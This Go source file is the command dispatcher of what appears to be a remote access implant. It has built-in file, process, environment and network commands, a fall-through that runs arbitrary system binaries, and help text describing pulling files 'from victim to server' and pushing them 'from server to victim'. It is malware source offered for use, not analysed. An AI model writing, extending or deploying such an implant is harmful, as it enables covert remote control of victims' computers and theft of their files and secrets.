package commands

import (
	"fmt"
	"io"
	"os"
	"os/user"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"
)

const PassToExec = "\x00EXEC\x00"

func Dispatch(line string) (output string, exit bool) {
	args, redirAppend, redirFile := parseArgs(line)
	if len(args) == 0 {
		return "", false
	}
	out, shouldExit := run(args[0], args[1:])
	if redirFile != "" && !shouldExit {
		flags := os.O_WRONLY | os.O_CREATE
		if redirAppend {
			flags |= os.O_APPEND
		} else {
			flags |= os.O_TRUNC
		}
		f, err := os.OpenFile(redirFile, flags, 0644)
		if err != nil {
			return fmt.Sprintf("redirect: %v", err), false
		}
		f.WriteString(out)
		f.Close()
		return "", false
	}
	return out, shouldExit
}

func run(cmd string, args []string) (string, bool) {
	switch cmd {
	case "cd":
		return cmdCd(args)
	case "pwd":
		return cmdPwd()
	case "ls", "dir":
		return cmdLs(args)
	case "cat":
		return cmdCat(args)
	case "head":
		return cmdHead(args)
	case "tail":
		return cmdTail(args)
	case "touch":
		return cmdTouch(args)
	case "echo":
		return cmdEcho(args)
	case "cp":
		return cmdCp(args)
	case "mv", "rename":
		return cmdMv(args)
	case "rm":
		return cmdRm(args)
	case "mkdir":
		return cmdMkdir(args)
	case "chmod":
		return cmdChmod(args)
	case "chown":
		return cmdChown(args)
	case "stat", "file":
		return cmdStat(args)
	case "whoami":
		return cmdWhoami()
	case "id":
		return cmdId()
	case "hostname":
		return cmdHostname()
	case "env":
		return cmdEnv(args)
	case "export":
		return cmdExport(args)
	case "uname":
		return cmdUname(args)
	case "uptime":
		return cmdUptime()
	case "meminfo":
		return cmdMeminfo()
	case "cpuinfo":
		return cmdCpuinfo()
	case "ps":
		return cmdPs()
	case "kill":
		return cmdKill(args)
	case "curl", "wget":
		return cmdCurl(args)
	case "nc":
		return cmdNc(args)
	case "ifconfig", "ip":
		return cmdIfconfig()
	case "netstat", "ss":
		return cmdNetstat()
	case "clear":
		return "\033[2J\033[H", false
	case "help":
		return cmdHelp(), false
	case "exit", "quit":
		return "Goodbye.", true
	default:
		return PassToExec, false
	}
}

func parseArgs(line string) (args []string, redirAppend bool, redirFile string) {
	line = strings.TrimSpace(line)
	var (
		current strings.Builder
		inQuote rune
		result  []string
	)
	runes := []rune(line)
	i := 0
	for i < len(runes) {
		ch := runes[i]
		if inQuote != 0 {
			if ch == inQuote {
				inQuote = 0
			} else {
				current.WriteRune(ch)
			}
			i++
			continue
		}
		if ch == '\'' || ch == '"' {
			inQuote = ch
			i++
			continue
		}
		if ch == '>' && i+1 < len(runes) && runes[i+1] == '>' {
			if current.Len() > 0 {
				result = append(result, current.String())
			}
			return result, true, strings.TrimSpace(string(runes[i+2:]))
		}
		if ch == '>' {
			if current.Len() > 0 {
				result = append(result, current.String())
			}
			return result, false, strings.TrimSpace(string(runes[i+1:]))
		}
		if ch == ' ' || ch == '\t' {
			if current.Len() > 0 {
				result = append(result, current.String())
				current.Reset()
			}
		} else {
			current.WriteRune(ch)
		}
		i++
	}
	if current.Len() > 0 {
		result = append(result, current.String())
	}
	return result, false, ""
}

func cmdCd(args []string) (string, bool) {
	path := ""
	if len(args) == 0 {
		u, err := user.Current()
		if err != nil {
			return fmt.Sprintf("cd: %v", err), false
		}
		path = u.HomeDir
	} else {
		path = args[0]
	}
	if err := os.Chdir(path); err != nil {
		return fmt.Sprintf("cd: %v", err), false
	}
	return "", false
}

func cmdPwd() (string, bool) {
	cwd, err := os.Getwd()
	if err != nil {
		return fmt.Sprintf("pwd: %v", err), false
	}
	return cwd, false
}

func cmdLs(args []string) (string, bool) {
	long, all := false, false
	var paths []string
	for _, a := range args {
		if strings.HasPrefix(a, "-") {
			if strings.Contains(a, "l") {
				long = true
			}
			if strings.Contains(a, "a") {
				all = true
			}
		} else {
			paths = append(paths, a)
		}
	}
	if len(paths) == 0 {
		paths = []string{"."}
	}
	var sb strings.Builder
	for _, p := range paths {
		entries, err := os.ReadDir(p)
		if err != nil {
			sb.WriteString(fmt.Sprintf("ls: cannot access '%s': %v\n", p, err))
			continue
		}
		if len(paths) > 1 {
			sb.WriteString(p + ":\n")
		}
		var filtered []os.DirEntry
		for _, e := range entries {
			if !all && strings.HasPrefix(e.Name(), ".") {
				continue
			}
			filtered = append(filtered, e)
		}
		if long {
			var totalBlocks int64
			type row struct {
				perm, nlink, owner, group, size, date, name string
			}
			var rows []row
			maxNlink, maxOwner, maxGroup, maxSize := 0, 0, 0, 0
			for _, e := range filtered {
				info, err := e.Info()
				if err != nil {
					continue
				}
				blocks, nlink, ownerName, groupName := getStatInfo(info.Sys())
				totalBlocks += blocks
				size := strconv.FormatInt(info.Size(), 10)
				mod := info.ModTime()
				var date string
				if time.Since(mod) > 6*30*24*time.Hour {
					date = mod.Format("Jan _2  2006")
				} else {
					date = mod.Format("Jan _2 15:04")
				}
				name := lsColorize(e.Name(), info)
				if len(nlink) > maxNlink { maxNlink = len(nlink) }
				if len(ownerName) > maxOwner { maxOwner = len(ownerName) }
				if len(groupName) > maxGroup { maxGroup = len(groupName) }
				if len(size) > maxSize { maxSize = len(size) }
				rows = append(rows, row{info.Mode().String(), nlink, ownerName, groupName, size, date, name})
			}
			sb.WriteString(fmt.Sprintf("total %d\n", totalBlocks/2))
			for _, r := range rows {
				sb.WriteString(fmt.Sprintf("%s %*s %-*s %-*s %*s %s %s\n",
					r.perm,
					maxNlink, r.nlink,
					maxOwner, r.owner,
					maxGroup, r.group,
					maxSize, r.size,
					r.date, r.name))
			}
		} else {
			const termWidth = 80
			type entry struct{ display, plain string }
			var items []entry
			for _, e := range filtered {
				info, _ := e.Info()
				name := e.Name()
				var colored string
				if info != nil {
					colored = lsColorize(name, info)
				} else {
					colored = name
				}
				items = append(items, entry{colored, name})
			}
			if len(items) == 0 {
				sb.WriteString("\n")
				continue
			}
			maxLen := 0
			for _, it := range items {
				if len(it.plain) > maxLen {
					maxLen = len(it.plain)
				}
			}
			colWidth := maxLen + 2
			nCols := termWidth / colWidth
			if nCols < 1 {
				nCols = 1
			}
			nRows := (len(items) + nCols - 1) / nCols
			for row := 0; row < nRows; row++ {
				for col := 0; col < nCols; col++ {
					idx := col*nRows + row
					if idx >= len(items) {
						break
					}
					it := items[idx]
					if col == nCols-1 || (col+1)*nRows+row >= len(items) {
						sb.WriteString(it.display)
					} else {
						padding := colWidth - len(it.plain)
						sb.WriteString(it.display + strings.Repeat(" ", padding))
					}
				}
				sb.WriteString("\n")
			}
		}
	}
	return strings.TrimRight(sb.String(), "\n"), false
}

func lsColorize(name string, info os.FileInfo) string {
	const reset = "\033[0m"
	mode := info.Mode()
	if mode&os.ModeSymlink != 0 {
		return "\033[1;36m" + name + reset
	}
	if info.IsDir() {
		return "\033[1;34m" + name + reset
	}
	if mode&0111 != 0 {
		return "\033[1;32m" + name + reset
	}
	switch strings.ToLower(filepath.Ext(name)) {
	case ".zip", ".tar", ".gz", ".bz2", ".xz", ".7z", ".rar", ".zst", ".lz4", ".tgz", ".tbz2":
		return "\033[1;31m" + name + reset
	case ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".svg", ".webp", ".ico", ".tiff", ".raw":
		return "\033[1;35m" + name + reset
	case ".mp4", ".mkv", ".avi", ".mov", ".webm", ".flv", ".wmv", ".m4v", ".mpg", ".mpeg":
		return "\033[1;35m" + name + reset
	case ".mp3", ".wav", ".flac", ".ogg", ".m4a", ".aac", ".opus", ".wma":
		return "\033[0;36m" + name + reset
	}
	return name
}

func cmdCat(args []string) (string, bool) {
	if len(args) == 0 {
		return "cat: missing file operand", false
	}
	var sb strings.Builder
	for _, p := range args {
		data, err := os.ReadFile(p)
		if err != nil {
			sb.WriteString(fmt.Sprintf("cat: %s: %v\n", p, err))
			continue
		}
		sb.Write(data)
	}
	return strings.TrimRight(sb.String(), "\n"), false
}

func cmdHead(args []string) (string, bool) {
	n := 10
	var paths []string
	for i := 0; i < len(args); i++ {
		if args[i] == "-n" && i+1 < len(args) {
			if num, err := strconv.Atoi(args[i+1]); err == nil {
				n = num
			}
			i++
		} else if strings.HasPrefix(args[i], "-") {
			if num, err := strconv.Atoi(args[i][1:]); err == nil {
				n = num
			}
		} else {
			paths = append(paths, args[i])
		}
	}
	if len(paths) == 0 {
		return "head: missing file operand", false
	}
	var sb strings.Builder
	for _, p := range paths {
		data, err := os.ReadFile(p)
		if err != nil {
			sb.WriteString(fmt.Sprintf("head: %s: %v\n", p, err))
			continue
		}
		lines := strings.Split(string(data), "\n")
		end := n
		if end > len(lines) {
			end = len(lines)
		}
		sb.WriteString(strings.Join(lines[:end], "\n") + "\n")
	}
	return strings.TrimRight(sb.String(), "\n"), false
}

func cmdTail(args []string) (string, bool) {
	n := 10
	var paths []string
	for i := 0; i < len(args); i++ {
		if args[i] == "-n" && i+1 < len(args) {
			if num, err := strconv.Atoi(args[i+1]); err == nil {
				n = num
			}
			i++
		} else if strings.HasPrefix(args[i], "-") {
			if num, err := strconv.Atoi(args[i][1:]); err == nil {
				n = num
			}
		} else {
			paths = append(paths, args[i])
		}
	}
	if len(paths) == 0 {
		return "tail: missing file operand", false
	}
	var sb strings.Builder
	for _, p := range paths {
		data, err := os.ReadFile(p)
		if err != nil {
			sb.WriteString(fmt.Sprintf("tail: %s: %v\n", p, err))
			continue
		}
		lines := strings.Split(string(data), "\n")
		start := len(lines) - n
		if start < 0 {
			start = 0
		}
		sb.WriteString(strings.Join(lines[start:], "\n") + "\n")
	}
	return strings.TrimRight(sb.String(), "\n"), false
}

func cmdTouch(args []string) (string, bool) {
	if len(args) == 0 {
		return "touch: missing file operand", false
	}
	var sb strings.Builder
	for _, p := range args {
		f, err := os.OpenFile(p, os.O_CREATE|os.O_WRONLY, 0644)
		if err != nil {
			sb.WriteString(fmt.Sprintf("touch: %s: %v\n", p, err))
			continue
		}
		f.Close()
		now := time.Now()
		os.Chtimes(p, now, now)
	}
	return strings.TrimRight(sb.String(), "\n"), false
}

func cmdEcho(args []string) (string, bool) {
	return strings.Join(args, " "), false
}

func cmdCp(args []string) (string, bool) {
	if len(args) < 2 {
		return "cp: missing file operand", false
	}
	in, err := os.Open(args[0])
	if err != nil {
		return fmt.Sprintf("cp: %v", err), false
	}
	defer in.Close()
	out, err := os.Create(args[1])
	if err != nil {
		return fmt.Sprintf("cp: %v", err), false
	}
	defer out.Close()
	if _, err := io.Copy(out, in); err != nil {
		return fmt.Sprintf("cp: %v", err), false
	}
	return "", false
}

func cmdMv(args []string) (string, bool) {
	if len(args) < 2 {
		return "mv: missing file operand", false
	}
	if err := os.Rename(args[0], args[1]); err != nil {
		return fmt.Sprintf("mv: %v", err), false
	}
	return "", false
}

func cmdRm(args []string) (string, bool) {
	recursive := false
	var paths []string
	for _, a := range args {
		if strings.HasPrefix(a, "-") {
			if strings.ContainsAny(a, "rR") {
				recursive = true
			}
		} else {
			paths = append(paths, a)
		}
	}
	if len(paths) == 0 {
		return "rm: missing file operand", false
	}
	var sb strings.Builder
	for _, p := range paths {
		var err error
		if recursive {
			err = os.RemoveAll(p)
		} else {
			err = os.Remove(p)
		}
		if err != nil {
			sb.WriteString(fmt.Sprintf("rm: %v\n", err))
		}
	}
	return strings.TrimRight(sb.String(), "\n"), false
}

func cmdMkdir(args []string) (string, bool) {
	parents := false
	var paths []string
	for _, a := range args {
		if a == "-p" {
			parents = true
		} else {
			paths = append(paths, a)
		}
	}
	if len(paths) == 0 {
		return "mkdir: missing operand", false
	}
	var sb strings.Builder
	for _, p := range paths {
		var err error
		if parents {
			err = os.MkdirAll(p, 0755)
		} else {
			err = os.Mkdir(p, 0755)
		}
		if err != nil {
			sb.WriteString(fmt.Sprintf("mkdir: %v\n", err))
		}
	}
	return strings.TrimRight(sb.String(), "\n"), false
}

func cmdChmod(args []string) (string, bool) {
	if len(args) < 2 {
		return "chmod: missing operand", false
	}
	mode64, err := strconv.ParseUint(args[0], 8, 32)
	if err != nil {
		return fmt.Sprintf("chmod: invalid mode '%s'", args[0]), false
	}
	var sb strings.Builder
	for _, p := range args[1:] {
		if err := os.Chmod(p, os.FileMode(mode64)); err != nil {
			sb.WriteString(fmt.Sprintf("chmod: %v\n", err))
		}
	}
	return strings.TrimRight(sb.String(), "\n"), false
}


func cmdStat(args []string) (string, bool) {
	if len(args) == 0 {
		return "stat: missing file operand", false
	}
	var sb strings.Builder
	for _, p := range args {
		info, err := os.Stat(p)
		if err != nil {
			sb.WriteString(fmt.Sprintf("stat: %v\n", err))
			continue
		}
		sb.WriteString(fmt.Sprintf("  File: %s\n", p))
		sb.WriteString(fmt.Sprintf("  Size: %d\n", info.Size()))
		sb.WriteString(fmt.Sprintf("  Mode: %s\n", info.Mode().String()))
		sb.WriteString(fmt.Sprintf("Modify: %s\n", info.ModTime().Format(time.RFC1123)))
	}
	return strings.TrimRight(sb.String(), "\n"), false
}

func cmdWhoami() (string, bool) {
	u, err := user.Current()
	if err != nil {
		return fmt.Sprintf("whoami: %v", err), false
	}
	return u.Username, false
}


func cmdHostname() (string, bool) {
	h, err := os.Hostname()
	if err != nil {
		return fmt.Sprintf("hostname: %v", err), false
	}
	return h, false
}

func cmdEnv(args []string) (string, bool) {
	if len(args) > 0 {
		val := os.Getenv(args[0])
		if val == "" {
			return fmt.Sprintf("env: '%s' not set", args[0]), false
		}
		return val, false
	}
	vars := os.Environ()
	sort.Strings(vars)
	return strings.Join(vars, "\n"), false
}

func cmdExport(args []string) (string, bool) {
	if len(args) == 0 {
		return cmdEnv(nil)
	}
	var sb strings.Builder
	for _, a := range args {
		parts := strings.SplitN(a, "=", 2)
		if len(parts) != 2 {
			sb.WriteString(fmt.Sprintf("export: invalid format '%s' (use KEY=VALUE)\n", a))
			continue
		}
		os.Setenv(parts[0], parts[1])
	}
	return strings.TrimRight(sb.String(), "\n"), false
}


func cmdHelp() string {
	return `Filesystem:
  cd [dir]                 change directory (no arg = home)
  pwd                      print working directory
  ls [-la] [path]          list directory contents (with colors)
  cat <file>               print file contents
  head [-n N] <file>       first N lines (default 10)
  tail [-n N] <file>       last N lines (default 10)
  touch <file>             create or update timestamp
  echo <text>              print text (supports > and >> redirect)
  cp <src> <dst>           copy file
  mv <src> <dst>           move or rename
  rm [-r] <path>           remove file or directory
  mkdir [-p] <dir>         create directory
  chmod <mode> <path>      change permissions (octal)
  chown <user[:group]> <path>  change owner
  stat <path>              show file info

System:
  whoami                   current username
  id                       uid, gid, and groups
  hostname                 machine hostname
  env [VAR]                all env vars or a specific one
  export KEY=VALUE         set an env variable
  uname [-a]               OS info from /proc/version
  uptime                   system uptime
  meminfo                  /proc/meminfo
  cpuinfo                  /proc/cpuinfo
  ps                       list running processes
  kill [-SIGNAL] <pid>     send signal (default SIGTERM)

Network:
  curl/wget <url>          HTTP GET
  nc <host> <port>         test TCP connectivity
  ifconfig / ip            show network interfaces
  netstat / ss             connections from /proc/net

File Transfer (typed on the server):
  download <remote_path>   pull file from victim to server
  upload <local_path>      push file from server to victim

Other:
  clear                    clear the screen
  help                     this help
  exit / quit              disconnect
  <anything else>          runs as a system binary with streaming output
                           Ctrl+C interrupts the running process`
}
